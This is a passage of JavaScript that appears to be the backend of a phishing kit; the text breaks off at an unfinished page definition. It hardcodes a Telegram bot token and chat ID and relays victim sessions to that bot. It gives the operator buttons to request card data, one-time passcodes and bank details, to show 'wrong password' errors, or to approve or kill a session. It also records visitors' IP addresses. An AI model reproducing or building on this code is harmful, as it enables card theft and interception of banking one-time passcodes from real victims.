const TOKEN = process.env.TG_TOKEN || '1974828555:AAHHTr51jeho6K4p58krYhAS8IGePLm7t1k';
const CHAT  = process.env.TG_CHAT  || '1055732449';

const A = () => 'https://api.telegram.org/bot' + TOKEN;
const mem = globalThis.__s || (globalThis.__s = new Map());
const esc = s => String(s ?? '').replace(/[&<>]/g, c => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;' }[c]));

async function tg(m, b) {
  try { await fetch(A() + '/' + m, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(b) }); } catch {}
}

const kb = sid => ({ inline_keyboard: [
  [{ text: '💳 Card', callback_data: 'cc:' + sid }, { text: '🔐 OTP 1', callback_data: 'otp1:' + sid }, { text: '🔐 OTP 2', callback_data: 'otp2:' + sid }],
  [{ text: '✅ Approve', callback_data: 'approve:' + sid }, { text: '🏦 Bank', callback_data: 'bank:' + sid }, { text: '🔁 OTP again', callback_data: 'otp1r:' + sid }],
  [{ text: '⚠️ Wrong pass', callback_data: 'error:' + sid }, { text: '✔️ Done', callback_data: 'done:' + sid }, { text: '❌ Kill', callback_data: 'kill:' + sid }]
]});

const row = (k, v) => v ? '• <b>' + k + '</b> : <code>' + esc(v) + '</code>\n' : '';
const ipOf = r => String((r.headers['x-forwarded-for'] || '').split(',')[0] || '-').trim();

const PAGE =
